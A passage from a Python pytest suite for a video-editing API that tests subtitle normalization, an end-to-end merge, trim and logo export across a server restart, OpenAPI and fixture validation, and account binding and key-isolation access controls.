                for chunk in resp.iter_bytes(256 * 1024):
                    fh.write(chunk)
                    h.update(chunk)
                    total += len(chunk)

        assert total == content_len
        assert h.hexdigest() == expected_sha
        meta_probe = verify_media_file(out_path, asset_id=out_asset_id, expected_kind="video")
        assert meta_probe.size_bytes >= target_bytes
        assert meta_probe.video_codec == "h264"


# ------------------------------------------------------------------ 10. Vietnamese SRT Normalizer & ASR Gate
def test_vietnamese_srt_normalizer_and_asr_unavailable_gate(tmp_path: Path) -> None:
    cap = probe_asr_capability()
    assert isinstance(cap.enabled, bool)
    assert cap.max_concurrency == 1

    # Normalize Vietnamese UTF-8 diacritics, monotonic ms timestamps, max 2 lines
    raw_segments = [
        ASRSegment(start_ms=0, end_ms=2500, text="Xin chào các bạn hôm nay chúng ta cùng kiểm thử hệ thống dựng video tiếng Việt chuẩn xác"),
        ASRSegment(start_ms=2400, end_ms=5000, text="Đảm bảo dấu tiếng Việt hiển thị đầy đủ và không bị chồng mốc thời gian"),
    ]
    srt_text = normalize_vietnamese_srt(raw_segments, max_chars_per_line=42, max_lines=2)
    assert "Xin chào" in srt_text
    assert "tiếng Việt" in srt_text
    blocks = [b.strip().splitlines() for b in srt_text.strip().split("\n\n") if b.strip()]
    assert len(blocks) >= 2
    # Each block: index, timestamp, and <= 2 text lines
    for block in blocks:
        assert len(block) <= 4, f"Exceeded 2 subtitle lines: {block}"

    # Disabled worker cleanly reports ASR_UNAVAILABLE without calling any external service
    disabled_worker = LocalVietnameseASRWorker(enabled_override=False)
    assert disabled_worker.capability().enabled is False
    with pytest.raises(ASRError) as exc_info:
        asyncio.run(disabled_worker.transcribe_to_srt(tmp_path / "dummy.mp4"))
    assert exc_info.value.code == "ASR_UNAVAILABLE"


# ------------------------------------------------------------------ 11. Full E2E on REAL Staging Server + REAL Restart
def _wait_port(port: int, timeout: float = 20.0) -> None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.5):
                return
        except OSError:
            time.sleep(0.2)
    raise TimeoutError(f"Server did not start on port {port}")


def test_e2e_5x10s_merge_50s_trim_48s_logo_preview_1080p_real_server_restart_and_renew(tmp_path: Path) -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    data_dir = tmp_path / "staging_live_data"
    inputs_dir = tmp_path / "inputs"
    inputs_dir.mkdir(parents=True, exist_ok=True)

    # Generate 5 synthetic 10s clips + 1 PNG logo
    colors = ["red", "green", "blue", "yellow", "purple"]
    freqs = [440, 523, 587, 659, 784]
    clips = [
        _make_synthetic_clip(inputs_dir / f"clip_{i+1}.mp4", duration_s=10.0, color=colors[i], freq=freqs[i])
        for i in range(5)
    ]
    logo = _make_synthetic_logo(inputs_dir / "logo.png")

    env = os.environ.copy()
    env.update({
        "MUSE2API_DATA_DIR": str(data_dir),
        "MUSE2API_DRIVER": "mock",
        "MUSE2API_EDIT_EXECUTOR": "mock",
        "MUSE2API_ADMIN_KEY": ADMIN_TOKEN,
        "MUSE2API_PORT": str(port),
        "MUSE2API_HOST": "127.0.0.1",
        "PYTHONPATH": str(Path(__file__).resolve().parents[1] / "src"),
    })

    server_log = tmp_path / "uvicorn_staging.log"

    def _start_server() -> subprocess.Popen[str]:
        log_fh = server_log.open("a", encoding="utf-8")
        proc = subprocess.Popen(
            [sys.executable, "-m", "uvicorn", "muse2api.app:create_app", "--factory", "--host", "127.0.0.1", "--port", str(port)],
            env=env,
            stdout=log_fh,
            stderr=log_fh,
            text=True,
        )
        _wait_port(port, timeout=25.0)
        return proc

    base = f"http://127.0.0.1:{port}"
    proc = _start_server()
    try:
        with httpx.Client(base_url=base, timeout=120.0) as http:
            admin_hdr = {"Authorization": f"Bearer {ADMIN_TOKEN}"}
            assert http.get("/healthz").status_code == 200

            # Create edit_v1 key & register dedicated account
            edit_key = http.post("/admin/keys", headers=admin_hdr, json={"name": "e2e-edit", "edit_v1": True}).json()["api_key"]
            hdr = {"Authorization": f"Bearer {edit_key}"}
            assert http.post(
                "/admin/edit/accounts", headers=admin_hdr,
                json={"account_ref": "ded_e2e_1", "label": "E2E Account", "lifecycle_state": "AVAILABLE", "health_state": "OK"},
            ).status_code == 201

            # Reserve -> Bind
            r_res = http.post("/v1/edit/accounts/reserve", headers=hdr, json={
                "contract_version": 1, "binding": None, "idempotency_key": "e2e-res",
                "payload": {"customer_ref": "cus_e2e", "order_ref": "ord_e2e"},
            })
            assert r_res.status_code == 200
            b_res = r_res.json()["binding"]
            v_res = r_res.json()["data"]["version"]

            exp1 = time.time() + 30 * 86400
            r_bind = http.post("/v1/edit/accounts/bind", headers=hdr, json={
                "contract_version": 1, "binding": b_res, "idempotency_key": "e2e-bind",
                "payload": {"order_ref": "ord_e2e", "receipt_ref": "rcpt_e2e", "expires_at": exp1, "expected_version": v_res},
            })
            assert r_bind.status_code == 200
            binding = r_bind.json()["binding"]
            bind_version = r_bind.json()["data"]["version"]

            # Create project
            proj_id = http.post("/v1/edit/projects", headers=hdr, json={
                "contract_version": 1, "binding": binding, "idempotency_key": "e2e-proj",
                "payload": {"project_ref": "proj_e2e", "title": "5x10s E2E"},
            }).json()["data"]["project_id"]

            # Upload 5x10s clips + logo
            clip_ids: list[str] = []
            for idx, cp in enumerate(clips):
                raw = cp.read_bytes()
                meta = json.dumps({"contract_version": 1, "binding": binding, "idempotency_key": f"e2e-clip-{idx}", "payload": {"project_id": proj_id, "kind": "video", "bytes": len(raw), "sha256": _sha256_bytes(raw)}})
                ru = http.post("/v1/edit/assets", headers=hdr, data={"metadata": meta}, files={"file": (cp.name, raw, "video/mp4")})
                assert ru.status_code == 200, ru.text
                clip_ids.append(ru.json()["data"]["asset_id"])

            logo_raw = logo.read_bytes()
            logo_meta = json.dumps({"contract_version": 1, "binding": binding, "idempotency_key": "e2e-logo", "payload": {"project_id": proj_id, "kind": "logo", "bytes": len(logo_raw), "sha256": _sha256_bytes(logo_raw)}})
            logo_id = http.post("/v1/edit/assets", headers=hdr, data={"metadata": logo_meta}, files={"file": ("logo.png", logo_raw, "image/png")}).json()["data"]["asset_id"]

            # Sync context
            ctx_id = http.post("/v1/edit/context/sync", headers=hdr, json={
                "contract_version": 1, "binding": binding, "idempotency_key": "e2e-ctx",
                "payload": {"project_id": proj_id, "skill_revision": "sys_v1", "preferences_revision": "p1", "context_digest": "sha256:e2e", "context": {"logo_pos": "top-left"}},
            }).json()["data"]["context_id"]

            def _submit_and_download(idem: str, mode: str, height: int, out_file: Path) -> tuple[str, str, dict[str, Any]]:
                ops = [
                    {"type": "concat", "asset_ids": clip_ids},
                    {"type": "trim", "start_ms": 0, "end_ms": 48000},
                    {"type": "overlay", "asset_id": logo_id, "x": 20, "y": 20},
                ]
                rj = http.post("/v1/edit/jobs", headers=hdr, json={
                    "contract_version": 1, "binding": binding, "idempotency_key": idem,
                    "payload": {"project_id": proj_id, "base_revision": 1, "context_id": ctx_id, "operations": ops, "output": {"mode": mode, "height_class": height, "aspect_ratio": "16:9"}},
                })
                assert rj.status_code == 202, rj.text
                jid = rj.json()["remote_id"]

                deadline = time.time() + 120.0
                jbody = None
                while time.time() < deadline:
                    rg = http.get(f"/v1/edit/jobs/{jid}", headers=_binding_headers(binding, api_key=edit_key))
                    jbody = rg.json()
                    if jbody["state"] in ("succeeded", "failed", "unknown", "needs_review"):
                        break
                    time.sleep(0.25)
                assert jbody and jbody["state"] == "succeeded", jbody
                out_aid = jbody["data"]["outputs"][0]["asset_id"]

                with http.stream("GET", f"/v1/edit/jobs/{jid}/result", params={"asset_id": out_aid}, headers=_binding_headers(binding, api_key=edit_key)) as rs:
                    assert rs.status_code == 200
                    expected_sha = rs.headers["X-Content-SHA256"]
                    with out_file.open("wb") as fh:
                        for chunk in rs.iter_bytes(256 * 1024):
                            fh.write(chunk)
                assert _sha256_file(out_file) == expected_sha
                return jid, out_aid, _ffprobe_json(out_file)

            # 1) Preview 480p (50s -> 48s + logo)
            prev_jid, _, prev_probe = _submit_and_download("e2e-prev", "preview", 480, tmp_path / "e2e_preview_480p.mp4")
            prev_dur = float(prev_probe["format"]["duration"])
            prev_v = next(s for s in prev_probe["streams"] if s["codec_type"] == "video")
            prev_a = next(s for s in prev_probe["streams"] if s["codec_type"] == "audio")
            assert 47.5 <= prev_dur <= 48.5, f"Unexpected preview duration: {prev_dur}"
            assert prev_v["height"] == 480
            assert prev_a["codec_name"] == "aac"

            # 2) Export Full HD 1080p (50s -> 48s + logo)
            exp_jid, exp_aid, exp_probe = _submit_and_download("e2e-exp", "export", 1080, tmp_path / "e2e_export_1080p.mp4")
            exp_dur = float(exp_probe["format"]["duration"])
            exp_v = next(s for s in exp_probe["streams"] if s["codec_type"] == "video")
            exp_a = next(s for s in exp_probe["streams"] if s["codec_type"] == "audio")
            assert 47.5 <= exp_dur <= 48.5, f"Unexpected export duration: {exp_dur}"
            assert exp_v["height"] == 1080
            assert exp_a["codec_name"] == "aac"

        # 3) REAL STAGING SERVER RESTART (kill & relaunch uvicorn on same data_dir)
        proc.terminate()
        proc.wait(timeout=10)
        proc = _start_server()

        with httpx.Client(base_url=base, timeout=30.0) as http:
            hdr = {"Authorization": f"Bearer {edit_key}"}
            # Reopen status, project, job & download result after restart
            r_st = http.get("/v1/edit/accounts/status", headers=_binding_headers(binding, api_key=edit_key))
            assert r_st.status_code == 200
            assert r_st.json()["state"] == "ACTIVE"

            r_pr = http.get(f"/v1/edit/projects/{proj_id}", headers=_binding_headers(binding, api_key=edit_key))
            assert r_pr.status_code == 200
            assert len(r_pr.json()["data"]["assets"]) >= 6

            r_jb = http.get(f"/v1/edit/jobs/{exp_jid}", headers=_binding_headers(binding, api_key=edit_key))
            assert r_jb.status_code == 200
            assert r_jb.json()["state"] == "succeeded"

            r_dl = http.get(f"/v1/edit/jobs/{exp_jid}/result", params={"asset_id": exp_aid}, headers=_binding_headers(binding, api_key=edit_key))
            assert r_dl.status_code == 200
            assert _sha256_bytes(r_dl.content) == r_dl.headers["X-Content-SHA256"]

            # 4) Renew after restart -> same account_ref, generation incremented
            r_ren = http.post("/v1/edit/accounts/renew", headers=hdr, json={
                "contract_version": 1, "binding": binding, "idempotency_key": "e2e-renew",
                "payload": {"order_ref": "ord_e2e_ren", "receipt_ref": "rcpt_e2e_ren", "expires_at": exp1 + 30 * 86400, "expected_version": bind_version},
            })
            assert r_ren.status_code == 200, r_ren.text
            renewed = r_ren.json()["binding"]
            assert renewed["account_ref"] == binding["account_ref"]
            assert renewed["generation"] == binding["generation"] + 1
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                proc.kill()


# ------------------------------------------------------------------ 12. Group 1: OpenAPI YAML & $ref Validation
def test_group1_openapi_yaml_valid_refs_and_paths() -> None:
    import yaml

    openapi_path = Path(__file__).resolve().parents[1] / "docs" / "edit-v1" / "openapi-edit-v1.yaml"
    assert openapi_path.is_file(), f"Missing {openapi_path}"
    spec = yaml.safe_load(openapi_path.read_text(encoding="utf-8"))
    assert isinstance(spec, dict)
    assert str(spec.get("openapi", "")).startswith("3.1")

    # Resolve every local $ref recursively
    refs_checked = 0

    def _walk(node: Any) -> None:
        nonlocal refs_checked
        if isinstance(node, dict):
            if "$ref" in node and isinstance(node["$ref"], str) and node["$ref"].startswith("#/"):
                parts = node["$ref"][2:].split("/")
                cur: Any = spec
                for part in parts:
                    part = part.replace("~1", "/").replace("~0", "~")
                    assert isinstance(cur, dict) and part in cur, f"Broken $ref: {node['$ref']}"
                    cur = cur[part]
                refs_checked += 1
            for v in node.values():
                _walk(v)
        elif isinstance(node, list):
            for item in node:
                _walk(item)

    _walk(spec)
    assert refs_checked >= 50, f"Expected >=50 resolved $refs, got {refs_checked}"

    paths = spec.get("paths") or {}
    required_paths = [
        "/v1/edit/capabilities",
        "/v1/edit/accounts/reserve",
        "/v1/edit/accounts/bind",
        "/v1/edit/accounts/renew",
        "/v1/edit/accounts/suspend",
        "/v1/edit/accounts/release",
        "/v1/edit/accounts/status",
        "/v1/edit/projects",
        "/v1/edit/projects/{project_id}",
        "/v1/edit/assets",
        "/v1/edit/context/sync",
        "/v1/edit/jobs",
        "/v1/edit/lookup",
        "/v1/edit/jobs/{job_id}",
        "/v1/edit/jobs/{job_id}/cancel",
        "/v1/edit/jobs/{job_id}/result",
    ]
    for p in required_paths:
        assert p in paths, f"Missing path in OpenAPI: {p}"


# ------------------------------------------------------------------ 13. Group 2: Capabilities Envelope & Simulated Flag
def test_group2_capabilities_envelope_simulated_and_asr_bool(tmp_path: Path) -> None:
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_cap_1"])
        r = client.get("/v1/edit/capabilities", headers={"Authorization": f"Bearer {edit_key}"})
        assert r.status_code == 200
        body = r.json()
        assert body["contract_version"] == 1
        assert "data" in body and isinstance(body["data"], dict)
        data = body["data"]
        assert data["edit_enabled"] is True
        assert data["executor_mode"] == "mock"
        assert data["simulated"] is True  # MUST be True in mock even when edit_enabled=True
        assert data["admin_test_only"] is True
        assert data["public_customer_enabled"] is False
        assert isinstance(data["asr_vi"]["enabled"], bool)
        limits = data["limits"]
        assert limits["storage_limit_bytes"] == 2_000_000_000
        assert limits["max_active_jobs_per_customer"] == 1
        assert limits["storage_ttl_seconds"] == 604800


# ------------------------------------------------------------------ 14. Group 3: Renew Mid-Job + Generation + Suspend/Cancel
def test_group3_renew_during_running_job_and_suspend_cancel(tmp_path: Path) -> None:
    clip = _make_synthetic_clip(tmp_path / "clip_g3.mp4", duration_s=2.0)
    executor = MockEditExecutor()
    executor.inject_delay_s = 0.6
    app, svc = _create_staging_app(tmp_path, executor=executor)

    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_g3"])
        hdr = {"Authorization": f"Bearer {edit_key}"}
        exp1 = time.time() + 30 * 86400

        # Reserve -> Bind
        r_res = client.post("/v1/edit/accounts/reserve", headers=hdr, json={
            "contract_version": 1, "binding": None, "idempotency_key": "g3-res",
            "payload": {"customer_ref": "cus_g3", "order_ref": "ord_g3"},
        })
        assert r_res.status_code == 200
        b_res = r_res.json()["binding"]
        v_res = r_res.json()["data"]["version"]

        r_bind = client.post("/v1/edit/accounts/bind", headers=hdr, json={
            "contract_version": 1, "binding": b_res, "idempotency_key": "g3-bind",
            "payload": {"order_ref": "ord_g3", "receipt_ref": "rc-g3", "expires_at": exp1, "expected_version": v_res},
        })
        assert r_bind.status_code == 200
        b_old = r_bind.json()["binding"]
        v_old = r_bind.json()["data"]["version"]

        proj = client.post("/v1/edit/projects", headers=hdr, json={
            "contract_version": 1, "binding": b_old, "idempotency_key": "g3-proj",
            "payload": {"project_ref": "pg3"},
        }).json()["data"]["project_id"]

        raw = clip.read_bytes()
        meta = json.dumps({"contract_version": 1, "binding": b_old, "idempotency_key": "g3-up", "payload": {"project_id": proj, "kind": "video", "bytes": len(raw), "sha256": _sha256_bytes(raw)}})
        aid = client.post("/v1/edit/assets", headers=hdr, data={"metadata": meta}, files={"file": ("c.mp4", raw, "video/mp4")}).json()["data"]["asset_id"]

        # Start slow running job on b_old
        r_job = client.post("/v1/edit/jobs", headers=hdr, json={
            "contract_version": 1, "binding": b_old, "idempotency_key": "g3-job",
            "payload": {"project_id": proj, "operations": [{"type": "trim", "asset_id": aid, "start_ms": 0, "end_ms": 1500}], "output": {"mode": "preview", "height_class": 480, "aspect_ratio": "16:9"}},
        })
        assert r_job.status_code == 202
        job_id = r_job.json()["remote_id"]

        # Renew WHILE job is running -> generation increments on SAME account
        r_ren = client.post("/v1/edit/accounts/renew", headers=hdr, json={
            "contract_version": 1, "binding": b_old, "idempotency_key": "g3-ren",
            "payload": {"order_ref": "ord_g3_ren", "receipt_ref": "rc-g3-ren", "expires_at": exp1 + 30 * 86400, "expected_version": v_old},
        })
        assert r_ren.status_code == 200, r_ren.text
        b_new = r_ren.json()["binding"]
        v_new = r_ren.json()["data"]["version"]
        assert b_new["account_ref"] == b_old["account_ref"]
        assert b_new["lease_ref"] == b_old["lease_ref"]
        assert b_new["generation"] == b_old["generation"] + 1

        # Wait for running job to finish cleanly on SAME account
        deadline = time.time() + 15.0
        jbody = None
        while time.time() < deadline:
            rg = client.get(f"/v1/edit/jobs/{job_id}", headers=_binding_headers(b_new, api_key=edit_key))
            assert rg.status_code == 200, rg.text
            jbody = rg.json()
            if jbody["state"] == "succeeded":
                break
            time.sleep(0.1)
        assert jbody and jbody["state"] == "succeeded", jbody

        # Reopen project with NEW generation succeeds; OLD generation returns 403 BINDING_MISMATCH
        assert client.get(f"/v1/edit/projects/{proj}", headers=_binding_headers(b_new, api_key=edit_key)).status_code == 200
        r_old = client.get(f"/v1/edit/projects/{proj}", headers=_binding_headers(b_old, api_key=edit_key))
        assert r_old.status_code == 403
        assert r_old.json()["error"]["code"] == "BINDING_MISMATCH"

        # Suspend transitions to EXPIRED_GRACE and increments generation
        r_sus = client.post("/v1/edit/accounts/suspend", headers=hdr, json={
            "contract_version": 1, "binding": b_new, "idempotency_key": "g3-sus",
            "payload": {"reason": "admin_hold", "expected_version": v_new},
        })
        assert r_sus.status_code == 200, r_sus.text
        assert r_sus.json()["state"] == "EXPIRED_GRACE"
        assert r_sus.json()["binding"]["generation"] == b_new["generation"] + 1


# ------------------------------------------------------------------ 15. Group 4: Lookup Strict Ownership & Binding Hardening
def test_group4_lookup_strict_ownership_and_binding_hardening(tmp_path: Path) -> None:
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        admin_hdr = {"Authorization": f"Bearer {ADMIN_TOKEN}"}
        edit_key_1, _ = _setup_keys_and_accounts(client, ["ded_lk_1", "ded_lk_2"])
        edit_key_2 = client.post("/admin/keys", headers=admin_hdr, json={"name": "other-service", "edit_v1": True}).json()["api_key"]
        hdr1 = {"Authorization": f"Bearer {edit_key_1}"}
        hdr2 = {"Authorization": f"Bearer {edit_key_2}"}

        # Reserve by service 1
        r_res = client.post("/v1/edit/accounts/reserve", headers=hdr1, json={
            "contract_version": 1, "binding": None, "idempotency_key": "lk-res-1",
            "payload": {"customer_ref": "cus_lk_1", "order_ref": "ord_lk_1"},
        })
        assert r_res.status_code == 200
        b_res = r_res.json()["binding"]
        v_res = r_res.json()["data"]["version"]

        # Service 1 lookup reserve with binding=None & matching customer_ref -> 200
        r_ok = client.post("/v1/edit/lookup", headers=hdr1, json={
            "contract_version": 1, "binding": None, "idempotency_key": "lk-q1",
            "payload": {"operation": "reserve", "idempotency_key": "lk-res-1", "customer_ref": "cus_lk_1"},
        })
        assert r_ok.status_code == 200
        assert r_ok.json()["binding"] == b_res

        # Service 2 peeking at Service 1's reserve -> 403 BINDING_MISMATCH
        r_cross_svc = client.post("/v1/edit/lookup", headers=hdr2, json={
            "contract_version": 1, "binding": None, "idempotency_key": "lk-q2",
            "payload": {"operation": "reserve", "idempotency_key": "lk-res-1", "customer_ref": "cus_lk_1"},
        })
        assert r_cross_svc.status_code == 403
        assert r_cross_svc.json()["error"]["code"] == "BINDING_MISMATCH"

        # Wrong customer_ref on reserve lookup -> 403 BINDING_MISMATCH
        r_wrong_cus = client.post("/v1/edit/lookup", headers=hdr1, json={
            "contract_version": 1, "binding": None, "idempotency_key": "lk-q3",
            "payload": {"operation": "reserve", "idempotency_key": "lk-res-1", "customer_ref": "cus_other"},
        })
        assert r_wrong_cus.status_code == 403
        assert r_wrong_cus.json()["error"]["code"] == "BINDING_MISMATCH"

        # Bind (increments generation b_res -> b_act)
        r_bind = client.post("/v1/edit/accounts/bind", headers=hdr1, json={
            "contract_version": 1, "binding": b_res, "idempotency_key": "lk-bind-1",
            "payload": {"order_ref": "ord_lk_1", "receipt_ref": "rc-lk-1", "expires_at": time.time() + 86400, "expected_version": v_res},
        })
        assert r_bind.status_code == 200
        b_act = r_bind.json()["binding"]

        # Non-reserve lookup WITHOUT binding -> 403 BINDING_MISMATCH
        r_no_bind = client.post("/v1/edit/lookup", headers=hdr1, json={
            "contract_version": 1, "binding": None, "idempotency_key": "lk-q4",
            "payload": {"operation": "bind", "idempotency_key": "lk-bind-1"},
        })
        assert r_no_bind.status_code == 403
        assert r_no_bind.json()["error"]["code"] == "BINDING_MISMATCH"

        # Non-reserve lookup accepts BOTH pre-op generation (b_res) and post-op generation (b_act)
        assert client.post("/v1/edit/lookup", headers=hdr1, json={
            "contract_version": 1, "binding": b_res, "idempotency_key": "lk-q5",
            "payload": {"operation": "bind", "idempotency_key": "lk-bind-1"},
        }).status_code == 200
        assert client.post("/v1/edit/lookup", headers=hdr1, json={
            "contract_version": 1, "binding": b_act, "idempotency_key": "lk-q6",
            "payload": {"operation": "bind", "idempotency_key": "lk-bind-1"},
        }).status_code == 200

        # Wrong generation (e.g. gen=99) -> 403 BINDING_MISMATCH
        bad_binding = {**b_act, "generation": 99}
        r_bad_gen = client.post("/v1/edit/lookup", headers=hdr1, json={
            "contract_version": 1, "binding": bad_binding, "idempotency_key": "lk-q7",
            "payload": {"operation": "bind", "idempotency_key": "lk-bind-1"},
        })
        assert r_bad_gen.status_code == 403
        assert r_bad_gen.json()["error"]["code"] == "BINDING_MISMATCH"


# ------------------------------------------------------------------ 16. Group 5: All JSON Fixtures Valid & Complete
def test_group5_all_json_fixtures_valid_and_complete() -> None:
    fx_dir = Path(__file__).resolve().parents[1] / "docs" / "edit-v1" / "fixtures"
    assert fx_dir.is_dir()
    assert (fx_dir / "INDEX.md").is_file()
    json_files = sorted(fx_dir.glob("*.json"))
    assert len(json_files) >= 10, f"Expected >=10 fixture JSON files, got {len(json_files)}"
    for jf in json_files:
        parsed = json.loads(jf.read_text(encoding="utf-8"))
        assert isinstance(parsed, (dict, list)), f"Invalid fixture JSON: {jf.name}"

    cap_real = json.loads((fx_dir / "01-capabilities.response.json").read_text(encoding="utf-8"))
    assert cap_real["data"]["asr_vi"]["enabled"] is True
    assert cap_real["data"]["simulated"] is False

    cap_mock = json.loads((fx_dir / "01b-capabilities-mock.response.json").read_text(encoding="utf-8"))
    assert cap_mock["data"]["executor_mode"] == "mock"
    assert cap_mock["data"]["simulated"] is True


# ------------------------------------------------------------------ 17. Release Hardening: Strict edit_v1 Key Isolation
def test_release_strict_edit_v1_key_isolation_all_non_edit_and_admin_routes(tmp_path: Path) -> None:
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_iso_1"])
        hdr = {"Authorization": f"Bearer {edit_key}"}

        # Allowed on /v1/edit/capabilities
        assert client.get("/v1/edit/capabilities", headers=hdr).status_code == 200

        # Strictly rejected (403) on ALL non-edit and admin routes
        blocked_calls = [
            ("POST", "/v1/chat/completions", {"model": "muse-chat", "messages": [{"role": "user", "content": "hi"}]}),
            ("POST", "/v1/responses", {"model": "muse-chat", "input": "hi"}),
            ("POST", "/v1/images/generations", {"model": "muse-image", "prompt": "cat"}),
            ("POST", "/v1/videos", {"model": "muse-video", "prompt": "cat"}),
            ("POST", "/v1/files", None),
            ("GET", "/v1/models", None),
            ("GET", "/admin/accounts", None),
            ("GET", "/admin/edit/accounts", None),
        ]
        for method, path, payload in blocked_calls:
            resp = client.request(method, path, headers=hdr, json=payload)
            assert resp.status_code == 403, f"Expected 403 on {method} {path}, got {resp.status_code}: {resp.text}"


# ------------------------------------------------------------------ 18. Release Hardening: Edit-Only Service Mode & Admin-Test Gate
def test_release_edit_only_service_mode_blocks_admin_and_shared(tmp_path: Path) -> None:
    # Seed a key + dedicated account first using full app, then boot edit_only_service=True on same data_dir
    data_dir = tmp_path / "edit_only_data"
    full_settings = Settings(data_dir=data_dir, driver="mock", edit_executor="mock", admin_key=ADMIN_TOKEN)
    with TestClient(create_app(full_settings)) as seed_client:
        edit_key, _ = _setup_keys_and_accounts(seed_client, ["ded_only_1"])

    edit_only_settings = Settings(
        data_dir=data_dir,
        driver="mock",
        edit_executor="mock",
        admin_key=ADMIN_TOKEN,
        edit_only_service=True,
    )
    with TestClient(create_app(edit_only_settings)) as client:
        hdr = {"Authorization": f"Bearer {edit_key}"}
        admin_hdr = {"Authorization": f"Bearer {ADMIN_TOKEN}"}

        # /healthz and /v1/edit/* are live
        assert client.get("/healthz").status_code == 200
        assert client.get("/v1/edit/capabilities", headers=hdr).status_code == 200

        # Shared admin & shared routes return 404; /admin/edit/* and /edit-pool return 404 via Cloudflare/proxy headers
        for method, path in [
            ("GET", "/admin/accounts"),
            ("POST", "/v1/chat/completions"),
            ("POST", "/v1/images/generations"),
            ("POST", "/v1/videos"),
            ("GET", "/v1/models"),
        ]:
            resp = client.request(method, path, headers=admin_hdr)
            assert resp.status_code == 404, f"Expected 404 on {method} {path} in edit_only_service mode, got {resp.status_code}"

        # Through Cloudflare Tunnel / reverse proxy, /admin/edit/* and /edit-pool MUST return 404
        for cf_hdr in ({"CF-Connecting-IP": "1.2.3.4"}, {"X-Forwarded-For": "1.2.3.4"}):
            assert client.get("/edit-pool", headers=cf_hdr).status_code == 404
            assert client.get("/admin/edit/accounts", headers={**admin_hdr, **cf_hdr}).status_code == 404

        # Admin-test-only gate rejects public_customer=True with 403 OPERATION_FORBIDDEN
        r_pub = client.post("/v1/edit/accounts/reserve", headers=hdr, json={
            "contract_version": 1, "binding": None, "idempotency_key": "pub-reject-1",
            "payload": {"customer_ref": "cus_pub", "order_ref": "ord_pub", "public_customer": True},
        })
        assert r_pub.status_code == 403
        assert r_pub.json()["error"]["code"] == "OPERATION_FORBIDDEN"


# ------------------------------------------------------------------ 19. Contract State Alignment: Live HTTP vs OpenAPI & Fixtures
def test_release_live_http_states_match_openapi_and_fixtures(tmp_path: Path) -> None:
    import yaml

    root = Path(__file__).resolve().parents[1]
    spec = yaml.safe_load((root / "docs" / "edit-v1" / "openapi-edit-v1.yaml").read_text(encoding="utf-8"))
    allowed_states = set(spec["components"]["schemas"]["EnvelopeState"]["enum"])
    fx_dir = root / "docs" / "edit-v1" / "fixtures"

    fx_res = json.loads((fx_dir / "02-accounts-reserve.json").read_text(encoding="utf-8"))
    fx_bind = json.loads((fx_dir / "03-accounts-bind-renew-status.json").read_text(encoding="utf-8"))
    fx_sus = json.loads((fx_dir / "04-accounts-suspend-release.json").read_text(encoding="utf-8"))
    fx_rel_un = json.loads((fx_dir / "04b-accounts-release-unused.json").read_text(encoding="utf-8"))
    fx_proj = json.loads((fx_dir / "05-projects.json").read_text(encoding="utf-8"))
    fx_asset = json.loads((fx_dir / "06-assets-multipart.json").read_text(encoding="utf-8"))
    fx_ctx = json.loads((fx_dir / "07-context-sync.json").read_text(encoding="utf-8"))
    fx_job = json.loads((fx_dir / "08-jobs-and-lookup.json").read_text(encoding="utf-8"))

    clip = _make_synthetic_clip(tmp_path / "clip_align.mp4", duration_s=2.0)
    app, _ = _create_staging_app(tmp_path)
    with TestClient(app) as client:
        edit_key, _ = _setup_keys_and_accounts(client, ["ded_al_1", "ded_al_2"])
        hdr = {"Authorization": f"Bearer {edit_key}"}

        # Unused reserve -> release
        r_un = client.post("/v1/edit/accounts/reserve", headers=hdr, json={
            "contract_version": 1, "binding": None, "idempotency_key": "al-res-un",
            "payload": {"customer_ref": "cus_al_un", "order_ref": "ord_al_un"},
        }).json()
        assert r_un["state"] == fx_res["response_200"]["state"] == "RESERVED"
        assert r_un["state"] in allowed_states

        r_rel_un = client.post("/v1/edit/accounts/release", headers=hdr, json={
            "contract_version": 1, "binding": r_un["binding"], "idempotency_key": "al-rel-un",
            "payload": {"reason": "unused", "expected_version": r_un["data"]["version"]},
        }).json()
        assert r_rel_un["state"] == fx_rel_un["release_unused_response_200"]["state"] == "AVAILABLE"
        assert r_rel_un["state"] in allowed_states

        # Active flow: reserve -> bind -> create_project -> get_project -> upload_asset -> sync_context -> submit_job -> lookup -> renew -> suspend -> release
        r_res = client.post("/v1/edit/accounts/reserve", headers=hdr, json={
            "contract_version": 1, "binding": None, "idempotency_key": "al-res",
            "payload": {"customer_ref": "cus_al", "order_ref": "ord_al"},
        }).json()
        exp = time.time() + 86400
        r_bind = client.post("/v1/edit/accounts/bind", headers=hdr, json={
            "contract_version": 1, "binding": r_res["binding"], "idempotency_key": "al-bind",
            "payload": {"order_ref": "ord_al", "receipt_ref": "rc-al", "expires_at": exp, "expected_version": r_res["data"]["version"]},
        }).json()
        assert r_bind["state"] == fx_bind["bind_response_200"]["state"] == "ACTIVE"
        b = r_bind["binding"]
        v = r_bind["data"]["version"]

        r_cp = client.post("/v1/edit/projects", headers=hdr, json={
            "contract_version": 1, "binding": b, "idempotency_key": "al-cp",
            "payload": {"project_ref": "p_al"},
        }).json()
        assert r_cp["state"] == fx_proj["create_response_200"]["state"] == "ACTIVE"
        pid = r_cp["data"]["project_id"]

        r_gp = client.get(f"/v1/edit/projects/{pid}", headers=_binding_headers(b, api_key=edit_key)).json()
        assert r_gp["state"] == fx_proj["get_response_200"]["state"] == "ACTIVE"

        raw = clip.read_bytes()
        meta = json.dumps({"contract_version": 1, "binding": b, "idempotency_key": "al-up", "payload": {"project_id": pid, "kind": "video", "bytes": len(raw), "sha256": _sha256_bytes(raw)}})
        r_up = client.post("/v1/edit/assets", headers=hdr, data={"metadata": meta}, files={"file": ("c.mp4", raw, "video/mp4")}).json()
        assert r_up["state"] == fx_asset["response_200"]["state"] == "ACTIVE"
        aid = r_up["data"]["asset_id"]

        r_ctx = client.post("/v1/edit/context/sync", headers=hdr, json={
            "contract_version": 1, "binding": b, "idempotency_key": "al-ctx",
            "payload": {"project_id": pid, "skill_revision": "s1", "preferences_revision": "p1", "context_digest": "sha256:al", "context": {}},
        }).json()
        assert r_ctx["state"] == fx_ctx["response_200"]["state"] == "received"

